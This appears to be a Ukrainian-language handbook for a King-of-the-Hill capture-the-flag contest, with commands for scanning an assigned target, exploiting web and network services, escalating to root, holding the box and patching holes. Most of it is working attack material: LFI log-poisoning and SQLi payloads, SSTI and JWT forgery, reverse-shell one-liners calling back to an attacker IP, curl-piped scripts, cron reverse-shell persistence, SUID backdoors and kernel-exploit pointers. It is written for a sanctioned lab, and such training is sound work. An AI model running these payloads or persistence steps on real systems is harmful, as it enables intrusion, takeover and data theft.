# BEST CTF '26 — KotH Handbook

> **King of the Hill.** Отримати **root** → вписати назву команди у **`/root/king.txt`** (платформа читає й нараховує бали за володіння). По дорозі збираєш прапорці.
>
> - Твій VPN IP: `10.8.N.x` · Ціль: `10.0.N0.10` (10.8.1.x→10.0.10.10, 10.8.2.x→10.0.20.10 …)
> - Флаг на платформу: лише `bestCTF{FLAG}` — без букви/номера. Сепаратори в слові `bestCTF` рандомні.
>
> **Межі (правила 3.3–3.9 — моніторинг сильний, за порушення бан):**
> - Атакуєш ТІЛЬКИ свою ціль. З гори НЕ атакуєш IP інших учасників (3.4).
> - НЕ вимикай машину, НЕ видаляй сервіси/системні файли, НЕ видаляй і НЕ змінюй прапорці, НЕ блокуй фаєрволом (3.3).
> - Перешкоджай з мірою. Замість гидити — **патч вразливостей** (заохочується).
> - Без DoS/флуду/брутфорсу платформи (3.9). **Без AI під час гри (3.6) — 30% балу.**

**Пошук по довіднику:** `grep -i "sudo" koth_handbook.md`

---

## Зміст
1. [VPN](#1-vpn)
2. [Скан + визначення сервісу](#2-скан--визначення-сервісу)
3. [FTP](#3-ftp) · [HTTP/веб](#4-http--веб) · [Flask](#5-flask--python) · [SSH](#6-ssh) · [SMB/NFS](#7-smb--nfs) · [Бази даних](#8-бази-даних) · [Дивні порти](#9-дивні-порти)
4. [Foothold + shell](#10-foothold--shell)
5. [Privesc → ROOT (15 блоків)](#11-privesc--root)
6. [king.txt + persistence](#12-kingtxt--persistence)
7. [Патч дірок](#13-патч-дірок)
8. [Моніторинг + вибивання](#14-моніторинг--вибивання)
9. [Передача файлів / pivot](#15-передача-файлів--pivot)
10. [Підготувати наперед](#16-підготувати-наперед)

---

## 1. VPN

```bash
sudo apt install -y wireguard resolvconf          # встановити (раз)
cp /mnt/c/Users/<user>/Downloads/bestctf26.conf ~/ctf/   # перенести з Windows
cd ~/ctf && sudo wg-quick up ./bestctf26.conf     # підняти тунель
sudo wg show            # має бути "latest handshake"
ip a                    # твоя адреса 10.8.N.x — запамʼятай N
curl -s http://10.0.N0.10/ | head -3   # ціль жива?
sudo wg-quick down ./bestctf26.conf    # опустити
```

**Граблі:**
- `resolvconf: command not found` → `sudo apt install -y resolvconf`
- Модуль ядра у WSL → PowerShell: `wsl --update`, `wsl --shutdown`, зайди знову
- SSH/файли зависають → у конфігу `MTU = 1380` → `MTU = 1280`
- Застрягла в режимі `>` → **Ctrl+C** (незакриті лапки)
- 1 конфіг = 1 пристрій; нове завантаження вимикає попереднє

---

## 2. Скан + визначення сервісу

```bash
nmap -p- --min-rate 10000 -T4 -Pn 10.0.N0.10 -oN fast.txt     # усі порти
nmap -sC -sV -p <знайдені> -Pn 10.0.N0.10 -oN deep.txt        # версії + скрипти
rustscan -a 10.0.N0.10 --range 1-65535 -- -sC -sV             # швидко → в nmap
sudo nmap -sU --top-ports 100 -Pn 10.0.N0.10                  # UDP
# без інструментів:
for p in $(seq 1 65535); do (echo >/dev/tcp/10.0.N0.10/$p) 2>/dev/null && echo open $p; done
```

**⚑ Визнач СЕРВІС банером, а не номером порту** (орги ховають SSH на 80 тощо):
```bash
nmap -sV -p- 10.0.N0.10                            # -sV читає банер
nc -nv 10.0.N0.10 <порт>                           # що відповість
printf 'HEAD / HTTP/1.0\r\n\r\n' | nc 10.0.N0.10 <порт>
```
- `SSH-2.0-OpenSSH` → SSH (навіть на 80) → `ssh -p 80 ...`
- `HTTP/1.1`, `Server:` → веб · `Werkzeug/Python` → Flask · `220 … FTP` → FTP
- бінарне сміття → саморобний TCP-сервіс

---

## 3. FTP

```bash
ftp 10.0.N0.10                       # anonymous / anonymous (або Enter)
#   у сесії: ls -la ; get <file> ; binary ; mget *
curl ftp://10.0.N0.10/ --user anonymous:anonymous
wget -r ftp://anonymous:anonymous@10.0.N0.10/      # вивантажити все
nmap --script ftp-anon,ftp-syst -p 21 10.0.N0.10
curl ftp://10.0.N0.10/secret.txt --user bob:Passw0rd   # з кредами
```
→ файли → креди/флаги → **реюз кредів на SSH**.

---

## 4. HTTP / веб

### Огляд
```bash
curl -I http://10.0.N0.10/
curl -s http://10.0.N0.10/ | head -80
curl -s http://10.0.N0.10/ | grep -o '<!--.*-->'   # флаги в коментарях
curl -s http://10.0.N0.10/robots.txt
curl -sk https://10.0.N0.10/                        # https (-k = ігнор серта)
whatweb http://10.0.N0.10/ ; nikto -h http://10.0.N0.10/
```

### Перебір контенту
```bash
gobuster dir -u http://10.0.N0.10 -w /usr/share/wordlists/dirb/common.txt -x php,txt,html,bak,zip
# без інструментів:
for w in admin api flag source backup dev config login upload internal secret .git .env; do
  echo "$(curl -s -o /dev/null -w '%{http_code}' http://10.0.N0.10/$w)  /$w"
done
curl -s http://10.0.N0.10/backup/     # зі слешем! без = 301
```

### Завжди руками
```bash
curl -s http://10.0.N0.10/.git/HEAD                 # є → git-dumper
curl -s http://10.0.N0.10/.env
curl -s http://10.0.N0.10/backup/backup.zip -o b.zip && unzip -o b.zip   # + zip-коментар!
curl -s http://10.0.N0.10/config.php.bak            # .bak віддає код як текст
```

### LFI — `?page=` `?file=` `?include=`
```bash
curl -s "http://10.0.N0.10/?page=/etc/passwd"
curl -s "http://10.0.N0.10/?page=../../../../etc/passwd"
curl -s "http://10.0.N0.10/?page=....//....//etc/passwd"          # обхід фільтра ../
# вихідний код php:
curl -s "http://10.0.N0.10/?page=php://filter/convert.base64-encode/resource=config.php" | base64 -d
# зручна функція:
getsrc(){ curl -s "http://10.0.N0.10/?page=php://filter/convert.base64-encode/resource=$1" | base64 -d; }
getsrc config.php
```

### LFI → RCE
```bash
curl -s -A "<?php system(\$_GET['c']); ?>" http://10.0.N0.10/     # 1) отруїти лог
curl -s "http://10.0.N0.10/?page=/var/log/nginx/access.log&c=id" # 2) виконати
curl -s "http://10.0.N0.10/?page=php://input" --data '<?php system("id"); ?>'
curl -s "http://10.0.N0.10/?page=data://text/plain;base64,$(echo '<?php system("id");?>'|base64)"
```

### SQLi — крок за кроком до таблиці
Місце інжекту: URL `?id=1` або поле форми. `-- -` коментує решту запиту; пробіл у URL = `%20`.
```sql
'                                                 -- 1) вразливо? лапка → помилка SQL = так
' ORDER BY 1-- -                                  -- 2) к-сть стовпців: 1,2,3... поки не зламається
' UNION SELECT 1,2,3-- -                           -- 3) які стовпці видно (стільки, скільки в кроці 2)
' UNION SELECT 1,version(),database()-- -          -- 4) версія і назва БД у видимі стовпці
' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()-- -   -- 5) ПЕРЕЛІК ТАБЛИЦЬ
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name=0x7573657273-- - -- 6) стовпці таблиці users (0x7573657273 = hex "users")
' UNION SELECT 1,username,password FROM users-- -  -- 7) ДІСТАТИ ДАНІ
admin'-- -          ' OR 1=1-- -                   -- обхід логіну
```
```bash
sqlmap -u "http://10.0.N0.10/item?id=1" --batch --dump   # автомат
```
> Синтаксис під MySQL. Postgres: `current_database()` замість `database()`; SQLite: `sqlite_master` замість `information_schema`.

### Інші дірки
```bash
; id   | id   $(id)   `id`   %0aid                 # command injection
?url=http://127.0.0.1:6379/                        # SSRF → внутрішні сервіси
<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>   # XXE
echo '<?php system($_GET["c"]); ?>' > sh.phtml     # upload web shell (обхід .php)
```

### IDOR / Broken Access Control
Доступ до чужого об'єкта за `id` без перевірки власника — підвид Broken Access Control (OWASP A01).
```bash
for i in $(seq 1 50); do echo -n "$i: "; curl -s -b "session=<наша>" \
  "http://10.0.N0.10/api/user/$i" | head -c 80; echo; done   # перебір чужих id
ffuf -s -w <(seq 1 1000) -b "session=<наша>" -u "http://10.0.N0.10/invoice?id=FUZZ" -fs 0
# ролі/функції без доступу: /admin, /export, /config під звичайною сесією
curl -s -b "session=<наша>" http://10.0.N0.10/admin                 # віддає → missing authz
# параметр-тамперинг: підміни роль/власника у тілі запиту
curl -s -X POST -b "session=<наша>" -d 'role=admin&user_id=1' http://10.0.N0.10/profile
```
> Флаги/креди часто лежать саме за IDOR: `/api/user/1` = акаунт адміна.

---

## 5. Flask / Python

```bash
curl -sI http://10.0.N0.10:5000/                   # Server: Werkzeug/Python
gobuster dir -u http://10.0.N0.10:5000/ -w /usr/share/wordlists/dirb/common.txt
# SSTI (головний вектор):
curl -s "http://10.0.N0.10:5000/?name={{7*7}}"     # 49 → вразливо
curl -s "http://10.0.N0.10:5000/?name={{cycler.__init__.__globals__.os.popen('id').read()}}"
# debug-режим Werkzeug → консоль = RCE:
curl -s "http://10.0.N0.10:5000/неіснуючий"        # шукай "Werkzeug Debugger"/Traceback
# API / JWT:
curl -s -X POST http://10.0.N0.10:5000/api/login -d '{"u":"admin","p":"admin"}' -H 'Content-Type: application/json'
```

### JWT Manipulation (підробка токена)
Три класичні діри: `alg:none`, слабкий/дефолтний секрет, RS256→HS256 confusion. Підробка токена = обхід авторизації (Broken Access Control).
```bash
echo "<JWT>" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null   # декод payload: шукай user/role/admin
# 1) alg:none — викинути підпис:
python3 -c 'import jwt;print(jwt.encode({"user":"admin","role":"admin"},"",algorithm="none"))'
# 2) слабкий секрет — брутфорс офлайн (НЕ по мережі → не брутфорс цілі, 3.9 ок):
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt          # знайшов секрет → підписуй свій
jwt_tool "<JWT>" -C -d /usr/share/wordlists/rockyou.txt            # або jwt_tool
# 3) Flask session cookie (підписаний SECRET_KEY):
flask-unsign --unsign --cookie "<cookie>" --wordlist /usr/share/wordlists/rockyou.txt
flask-unsign --sign --cookie "{'user':'admin'}" --secret '<знайдений>'
```
> Знайшов `SECRET_KEY` через SSTI `{{config}}`, LFI чи `.env` — одразу підписуй токен адміна, брутфорс не потрібен.

---

## 6. SSH

```bash
ssh user@10.0.N0.10
ssh -p 80 user@10.0.N0.10                          # SSH на НЕ-22 порту
ssh -i id_rsa user@10.0.N0.10                      # по ключу (chmod 600 id_rsa!)
ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null user@10.0.N0.10
```
**Звідки креди:** config.php/.env (LFI/backup) · `/etc/passwd` (імена) · реюз пароля БД · `.bash_history` · `.ssh/id_rsa` інших юзерів.
```bash
curl -s "http://10.0.N0.10/?page=/home/bob/.ssh/id_rsa" > id_rsa; chmod 600 id_rsa
```

---

## 7. SMB / NFS

```bash
smbclient -L //10.0.N0.10/ -N                      # шари без пароля
smbclient //10.0.N0.10/share -N                    # зайти: ls, get, recurse ON
smbmap -H 10.0.N0.10 ; enum4linux -a 10.0.N0.10
nmap --script smb-vuln* -p445 10.0.N0.10
# NFS:
showmount -e 10.0.N0.10
sudo mount -t nfs 10.0.N0.10:/export /mnt/nfs
```

---

## 8. Бази даних

```bash
mysql -h 10.0.N0.10 -u root                        # часто root без пароля
#   SHOW DATABASES; USE app; SHOW TABLES; SELECT * FROM users;
psql -h 10.0.N0.10 -U postgres
redis-cli -h 10.0.N0.10                            # INFO ; KEYS * ; GET flag
#   Redis RCE: CONFIG SET dir /var/www/html ; CONFIG SET dbfilename sh.php ; SAVE
mongo 10.0.N0.10                                   # show dbs; use x; db.c.find()
```
→ креди з БД → реюз на SSH.

---

## 9. Дивні порти

```bash
nc -nv 10.0.N0.10 31337                            # банер; help, version, Enter
curl -sI http://10.0.N0.10:31337/                  # це веб? Werkzeug → Flask
nmap -sV -p 31337 10.0.N0.10
```
Варіанти «заумного»: SSH на 80 (дивись банер) · `curl -H 'Host: internal'` (vhost) · port knocking · `curl -k` + CN серта.

---

## 10. Foothold + shell

```bash
# listener у себе (там, де VPN!):
rlwrap nc -lvnp 4444
# на цілі (підстав 10.8.N.x):
bash -i >& /dev/tcp/10.8.N.x/4444 0>&1
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("10.8.N.x",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.8.N.x 4444 >/tmp/f
# стабілізація TTY:
python3 -c 'import pty;pty.spawn("/bin/bash")'     # Ctrl+Z →
stty raw -echo; fg                                 # → Enter
export TERM=xterm; stty rows 50 columns 200
# передати інструменти (на цілі нема інтернету):
cd ~/ctf/tools && python3 -m http.server 80        # у себе
curl http://10.8.N.x/linpeas.sh | sh               # на цілі
```

---

## 11. Privesc → ROOT

> **Як це працює:** це НЕ одна кнопка, а петля. Усе виконуєш **НА ЦІЛІ**, у shell з foothold (перевір: `whoami; id` — не `cortis@DESKTOP`). Цикл: **enum → читаєш вивід → бачиш що погано → береш шаблон → підставляєш РЕАЛЬНІ імена → `id`**. `uid=0(root)` = вийшло. Заглушки `./suid_bin`, `<unit>`, `ХЕШ` заміняй тим, що показав enum. Конкретні трюки — **gtfobins.github.io** (офлайн).

### 0 · Старт — enum
```bash
id; sudo -l; uname -a
curl http://10.8.N.x/linpeas.sh | sh               # автоскан усіх векторів
./pspy64                                            # cron/процеси root живцем, без root
find / -perm -4000 -type f 2>/dev/null             # SUID
find / -perm -2000 -type f 2>/dev/null             # SGID
getcap -r / 2>/dev/null                             # capabilities
```

### 1 · sudo
```bash
sudo -l                                   # що дозволено як root (читай кожен рядок)
# приклад: (root) NOPASSWD: /usr/bin/find  → дивись find на gtfobins:
sudo find . -exec /bin/sh \; -quit
sudo vim -c ':!/bin/sh'                    # vim/vi
sudo less /etc/profile    # → !/bin/sh    # less/more/man
sudo awk 'BEGIN {system("/bin/sh")}'       # awk
sudo env /bin/sh                           # env
sudo python3 -c 'import os;os.system("/bin/sh")'   # python/perl/ruby
sudo nmap --interactive   # → !sh          # старий nmap
sudo -V | head -1                          # версія sudo → CVE (блок 14)
sudo -u#-1 id                              # CVE-2019-14287 (sudo < 1.8.28)
# Baron Samedit CVE-2021-3156: sudo 1.8.2–1.9.5p1 → root навіть БЕЗ прав sudo (searchsploit)
# env_keep+=LD_PRELOAD у sudo -l → блок 9
```

### 2 · SUID / SGID → GTFOBins
```bash
bash -p                                    # SUID bash → root-shell
./find . -exec /bin/sh -p \; -quit         # SUID find/nmap/vim/awk
strings ./suid_bin | grep -iE 'system|exec|/bin'   # кастомний → PATH hijack (блок 8)
```

### 3 · SUID-читання → ключ root
```bash
./suid_cat /root/.ssh/id_rsa > id_rsa      # SUID cat/head/cp читає файли root
./suid_cat /etc/shadow                     # або хеш root → крек офлайн
chmod 600 id_rsa; ssh -i id_rsa root@10.0.N0.10
```

### 4 · Capabilities
```bash
getcap -r / 2>/dev/null                    # cap_setuid / cap_dac_read_search
./python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'   # cap_setuid+ep
# cap_dac_read_search → читати будь-який файл (/etc/shadow, /root/...)
```

### 5 · Cron / timers
```bash
cat /etc/crontab; ls -la /etc/cron.d /etc/cron.*
./pspy64                                    # ловить приховані cron
echo 'bash -i >& /dev/tcp/10.8.N.x/4444 0>&1' >> /path/writable.sh   # writable cron-скрипт
# cron з tar/rsync і * → wildcard injection (--checkpoint-action)
```

### 6 · systemd / сервіси
```bash
systemctl list-timers; ls -la /etc/systemd/system/     # writable .service/.timer?
# ExecStart=/tmp/x.sh (твій) → sudo systemctl restart <unit>
```

### 7 · Writable sensitive files
```bash
ls -la /etc/passwd /etc/shadow /etc/sudoers /etc/sudoers.d
openssl passwd -1 -salt x pass             # writable /etc/passwd → хеш
echo 'h4x:ХЕШ:0:0:root:/root:/bin/bash' >> /etc/passwd; su h4x
echo '<user> ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/x    # writable sudoers
```

### 8 · PATH hijack
```bash
strings ./suid_bin                         # виклик команди без /повного/шляху?
echo '/bin/bash -p' > /tmp/service; chmod +x /tmp/service
export PATH=/tmp:$PATH; ./suid_bin
```

### 9 · LD_PRELOAD / зла .so
```bash
# sudo -l → env_keep+=LD_PRELOAD
gcc -fPIC -shared -o /tmp/x.so x.c -nostartfiles   # .so з setuid(0)+system("/bin/bash")
sudo LD_PRELOAD=/tmp/x.so <дозволений_бінар>
```

### 10 · Групи (дивись `id`)
```bash
id                                         # docker / lxd / disk / adm
docker run -v /:/mnt --rm -it alpine chroot /mnt sh      # група docker → root хоста
# lxd/lxc: lxc init img c -c security.privileged=true (+ mount /)
debugfs /dev/sda1                          # група disk → читати сирий диск
```

### 11 · NFS (з твоєї машини)
```bash
cat /etc/exports; showmount -e 10.0.N0.10  # no_root_squash?
sudo mount -t nfs 10.0.N0.10:/share /mnt; cp /bin/bash /mnt/b; chmod +s /mnt/b
# на цілі: /share/b -p → root
```

### 12 · Kernel / OS CVE
```bash
uname -a; cat /etc/os-release
ls -la /usr/bin/pkexec                     # PwnKit CVE-2021-4034 (polkit)
# DirtyPipe (5.8–5.16) · DirtyCow · Baron Samedit — качай експлойти офлайн наперед
```

### 13 · Креди всюди → реюз
```bash
grep -riE 'password|secret|api_key' /var/www /opt /home 2>/dev/null
cat /home/*/.bash_history ~/.bash_history
cat /home/*/.ssh/id_rsa
env; cat /proc/*/environ 2>/dev/null
```

### 14 · Версія ПЗ → searchsploit → root
```bash
sudo apt install -y exploitdb; searchsploit -u      # ПІДГОТОВКА у себе наперед!
screen --version; sudo -V; uname -a; dpkg -l | grep -i <прога>   # 1) версії
searchsploit screen 4.5.0                           # 2) експлойт під версію
# приклад: screen 4.5.0 → CVE-2017-5618 → root (SUID screen, готовий скрипт)
searchsploit -m 41154                               # 3) вивантажити
# 4) у себе: python3 -m http.server 80
#    ціль: curl http://10.8.N.x/e > e; chmod +x e; ./e; id
```

---

## 12. king.txt + persistence

> Роби **ОДРАЗУ** після root, інакше тебе виб'ють твоїм же входом.
```bash
echo "НАЗВА_КОМАНДИ" > /root/king.txt      # захопити вершину (не видаляй файл!)
cat /root/king.txt
mkdir -p /root/.ssh
echo 'ssh-ed25519 AAAA...твій' >> /root/.ssh/authorized_keys   # свій ключ
(crontab -l 2>/dev/null; echo "* * * * * bash -c 'bash -i >& /dev/tcp/10.8.N.x/4444 0>&1'") | crontab -
cp /bin/bash /tmp/.b && chmod +s /tmp/.b   # запасний SUID-бекдор → /tmp/.b -p
```

---

## 13. Патч дірок

> Правило 3.3 заохочує патчити. **Золоте правило:** діру закрив — сервіс лишається ЖИВИМ і відповідає. Знести сервіс = порушення.
```bash
# знайти вразливий код:
grep -rn "include(\$_GET" /var/www/ 2>/dev/null
grep -rnE "system\(|exec\(|shell_exec\(|popen\(|eval\(" /var/www/ 2>/dev/null
grep -rn "debug=True" /opt /srv /home 2>/dev/null
```
**Патч LFI (whitelist):** `$p=$_GET['page']??'home.php'; include(in_array($p,['home.php','about.php'])?$p:'home.php');`
```bash
nano /var/www/html/index.php
curl -s http://127.0.0.1/ | head                 # сайт живий?
curl -s "http://127.0.0.1/?page=/etc/passwd"     # LFI закрито?
```
- **RCE** → прибери `system()/eval()` або whitelist символів
- **Flask** → прибери `debug=True`, перезапусти
- **upload** → лише картинки (розшир.+MIME); видали чужі .php з /uploads
- **креди** → `passwd www-data`, онови в config; прибери ЧУЖІ ключі з authorized_keys (рядок, не файл)

Перевіряй після КОЖНОГО патчу: сервіс віддає сторінку + твій експлойт більше не проходить. **Нотуй правки** (орги спитають).

---

## 14. Моніторинг + вибивання

```bash
# хто на машині:
w ; who -a ; last -a | head
ps aux | grep -E 'nc |ncat|/bin/sh|bash -i|python.*socket'   # чужі шели
ss -tnp ; ss -tlnp                                            # зʼєднання / ліснери
# дашборд в одному вікні:
watch -n 3 'echo ==KING==; cat /root/king.txt; echo ==WHO==; w; echo ==NET==; ss -tnp 2>/dev/null | grep ESTAB'
tail -f /var/log/auth.log ; tail -f /var/log/nginx/access.log
# вибити чужу сесію (визнач ЧИЙ pts — не вбий свою!):
w ; pkill -KILL -t pts/3 ; kill -9 <PID> ; loginctl terminate-session <id>
```
**Якщо б'ють тебе назад:**
```bash
lsattr /root/king.txt; chattr -i /root/king.txt   # зняли immutable
echo "НАЗВА_КОМАНДИ" > /root/king.txt
export PATH=/usr/bin:/bin:/usr/sbin:/sbin         # підмінили бінар/PATH
ps aux | grep urandom; kill -9 <PID>              # заливають термінал
```
> **НЕ роби (→ бан 3.3/3.9):** `while true; do pkill...; done` · `cat /dev/urandom > /dev/pts/N` · `chattr +i` на прапорці · `rm` бінарників · iptables-блок.

---

## 15. Передача файлів / pivot

### Передача файлів
```bash
# роздати з себе → забрати на ціль:
cd ~/ctf/tools && python3 -m http.server 80
curl http://10.8.N.x/file -o /tmp/file
# забрати З цілі:
nc -lvnp 9001 > loot.tar          # у себе
tar czf - /dir | nc 10.8.N.x 9001 # на цілі
# base64 коли нема трансферу:
base64 -w0 file                   # на цілі → копіюєш; у себе: echo '<b64>' | base64 -d > file
```

### Pivot / тунелі — нащо
Сервіс на цілі часто слухає лише `127.0.0.1` (БД, адмінка, API) → **ззовні не видно**, твій `redis-cli -h 10.0.N0.10` не підключається. Тунель «простягає» цей локальний порт до тебе, щоб бити своїми інструментами. **Ознака:** у `ss -tlnp` на цілі є порт, якого НЕ було в зовнішньому nmap — там часто флаг або шлях до root.

```bash
# ssh -L (коли є SSH-доступ) — найпростіше:
ssh -L 9000:127.0.0.1:6379 user@10.0.N0.10   # локальний 9000 у тебе → 127.0.0.1:6379 цілі
redis-cli -h 127.0.0.1 -p 9000                # бʼєш по сервісу цілі, ніби він у тебе

# chisel (лише shell, без SSH):
./chisel server -p 8000 --reverse             # у себе
./chisel client 10.8.N.x:8000 R:9000:127.0.0.1:6379   # на цілі (тягнеш через http.server)
redis-cli -h 127.0.0.1 -p 9000

# socat (грубий релей на цілі):
socat TCP-LISTEN:9000,fork TCP:127.0.0.1:6379 # на цілі: відкриває порт назовні
redis-cli -h 10.0.N0.10 -p 9000               # зі своєї машини
#  ⚠ socat видно ВСІМ командам — на KotH краще ssh -L / chisel (тунель лише до тебе)
```
**Коли який:** `ssh -L` якщо є SSH · `chisel` якщо лише reverse shell · `socat` грубий релей (менш бажаний — видно всім).

---

## 16. Підготувати наперед

Бінарники в `~/ctf/tools/` (роздаєш через `python3 -m http.server`):
`linpeas.sh` · `pspy64` · `chisel` · `socat` · статичний `nmap` · `busybox`

Офлайн-бази й шпаргалки (на цілі інтернету нема!):
- **`searchsploit` / exploitdb** — `sudo apt install -y exploitdb && searchsploit -u`
- SecLists (`common.txt`), revshells.com, **GTFOBins**, PayloadsAllTheThings, HackTricks (збережи HTML)

Утиліти в себе:
```bash
sudo apt install -y nmap gobuster ffuf netcat-traditional ncat smbclient \
  ftp curl wget python3 sqlmap nfs-common redis-tools \
  mysql-client postgresql-client rlwrap unzip dirb exploitdb
wget https://raw.githubusercontent.com/CiscoCXSecurity/enum4linux/master/enum4linux.pl && chmod +x enum4linux.pl
```

---

## TL;DR
```
VPN → scan → ВИЗНАЧ СЕРВІС БАНЕРОМ → гілка порту → foothold (LFI/RCE/SSTI/креди) →
стабілізувати shell → PRIVESC (enum → вектор → id=0) → ROOT →
echo команда > /root/king.txt + persistence ПЕРШИМ → ПАТЧ своєї діри (сервіс живий) →
флаги на платформу → МОНІТОР (king/w/ss/auth.log) → вибивати + утримувати
```

| Приносить бали | Веде під бан (3.3–3.9) |
|---|---|
| root + king.txt, розумний патч, persistence, `pkill -t` разово, моніторинг, здача флагів | видалити/змінити прапорці, знести сервіс/машину, фаєрвол-блок, нескінченні pkill/флуд, атака сусідів з гори, AI (−30%) |

> **14 листопада під час етапів AI заборонений (3.6).** Цей файл — підготовка. Під час гри — сама/командою.
